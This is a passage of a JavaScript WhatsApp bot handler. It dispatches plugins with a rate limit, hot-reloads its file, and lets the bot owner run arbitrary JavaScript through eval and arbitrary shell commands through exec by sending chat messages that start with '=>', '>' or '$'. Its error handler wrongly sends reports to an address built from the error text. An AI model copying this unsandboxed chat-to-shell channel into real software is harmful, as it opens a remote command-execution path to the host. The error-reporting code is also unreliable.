const eagledex = { isOwner, isGroupOwner, isMainOwner, isBot, reply,replymenu,sendBtn,command,isCmd, text, botNumber, prefix, reply,fetchJson,example, totalfeature,conn,m,q,mime,sleep,fkontak,addPremiumUser, args,delPremiumUser,isPremium,trashpic,trashdebug,sleep,isAdmins,groupAdmins,isBotAdmins,quoted,from,groupMetadata,downloadAndSaveMediaMessage,heaven,loading,quotedMessage,sender,senderNumber,downloadContentFromMessage,pushname,participants,generateWAMessageFromContent,proto,mess,msgR,ephoto,trashgc,db:global.db,setting,budy}
for (let plugin of plugins) {
if (plugin.command.find(e => e == command.toLowerCase())) {
pluginsDisable = false
if (typeof plugin !== "function") return
// Rate limit: 3 seconds per command per user (skip for owner)
if (!isMainOwner) {
  const wait = isRateLimited(sender, command, 3000)
  if (wait) {
    await reply(`⏳ Slow down! Please wait *${wait}s* before using *${prefix}${command}* again.`)
    return
  }
}
await plugin(m, eagledex)
}
}
if (!pluginsDisable) return
// ======= Owner Eval / Shell (owner only) =======
if (budy.startsWith('=>')) {
if (!isMainOwner) return
function Return(sul) {
sat = JSON.stringify(sul, null, 2)
bang = util.format(sat)
if (sat == undefined) {
bang = util.format(sul)
}
return reply(bang)
}
try {
reply(util.format(eval(`(async () => { return ${budy.slice(3)} })()`)))
} catch (e) {
reply(String(e))
}
}

if (budy.startsWith('>')) {
if (!isMainOwner) return
let kode = budy.trim().split(/ +/)[0]
let teks
try {
teks = await eval(`(async () => { ${kode == '>>' ? 'return' : ''} ${q}})()`)
} catch (e) {
teks = e
} finally {
await reply(require('util').format(teks))
}
}

if (budy.startsWith('$')) {
if (!isMainOwner) return
exec(budy.slice(2), (err, stdout) => {
if (err) return reply(`${err}`)
if (stdout) return reply(stdout)
})
}

} catch (err) {
  let error = err.stack || err.message || util.format(err);
  console.log('====== ERROR REPORT ======');
  console.log(error);
  console.log('==========================');

  await conn.sendMessage(`${error}@s.whatsapp.net`, {
    text: `⚠️ *ERROR!*\n\n📌 *Message:* ${err.message || '-'}\n📂 *Stack Trace:*\n${error}`,
    contextInfo: { forwardingScore: 9999999, isForwarded: true }
  }, { quoted: m });
}
}
//━━━━━━━━━━━━━━━━━━━━━━━━//
// File Update
let file = require.resolve(__filename)
fs.watchFile(file, () => {
fs.unwatchFile(file)
console.log(`Update File 📁 : ${__filename}`)
delete require.cache[file]
require(file)
})
